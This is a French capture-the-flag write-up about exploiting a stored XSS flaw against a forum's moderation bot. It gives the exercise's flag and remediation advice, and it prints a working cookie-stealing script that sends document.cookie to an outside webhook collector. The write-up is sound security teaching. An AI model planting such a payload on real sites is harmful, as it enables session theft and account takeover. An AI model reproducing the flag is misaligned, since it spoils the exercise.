# Faille 03 — XSS stocké (contre le bot de modération)

**OWASP :** A03:2021 – Injection (Cross-Site Scripting)
**Flag :** `FLAG{xss_st0r3d_1s_n0t_4_f34tur3_w1l}`

## De quoi il s’agit
XSS stocké (persistant) : l’entrée de l’attaquant est enregistrée côté serveur
puis rendue plus tard **sans encodage de sortie** dans le navigateur d’un autre
utilisateur, ce qui exécute du JavaScript arbitraire dans *sa* session.

## Comment la faille fonctionne
1. Le forum annonce : *« Every new post is opened by our automated moderation
   bot for review, usually within a minute. »* → un client automatisé
   privilégié va rendre notre contenu.

2. Nous plantons un script voleur de cookies. Il se déclenche dans le contexte
   du **bot** :

   ```html
   <script>fetch('https://webhook.site/68f5b676-248c-45d4-bb68-cd73cdeb63d8?c='+encodeURIComponent(document.cookie))</script>
   ```

3. Le bot le rend et notre collecteur reçoit ses cookies — et le flag.

   ![exfiltration + flag](Resources/sxss5.png)

## Conséquences
Vol de session / prise de contrôle du compte de tout utilisateur (ici, le bot
de modération) qui consulte le contenu de l’attaquant — le cookie n’est **pas
`HttpOnly`**, donc `document.cookie` renvoie le jeton de session brut.

## Comment cela aurait pu être évité (remédiation)
- **Encodage de sortie adapté au contexte** de tout contenu utilisateur au
  rendu (le correctif principal).
- Définir les cookies de session **`HttpOnly`**, `Secure`, `SameSite` — un
  script qui s’exécute ne peut alors toujours pas lire le cookie.
- Déployer une **Content-Security-Policy** stricte pour bloquer les scripts
  inline / d’exfiltration. Trois couches indépendantes ; Darkly n’en a aucune.
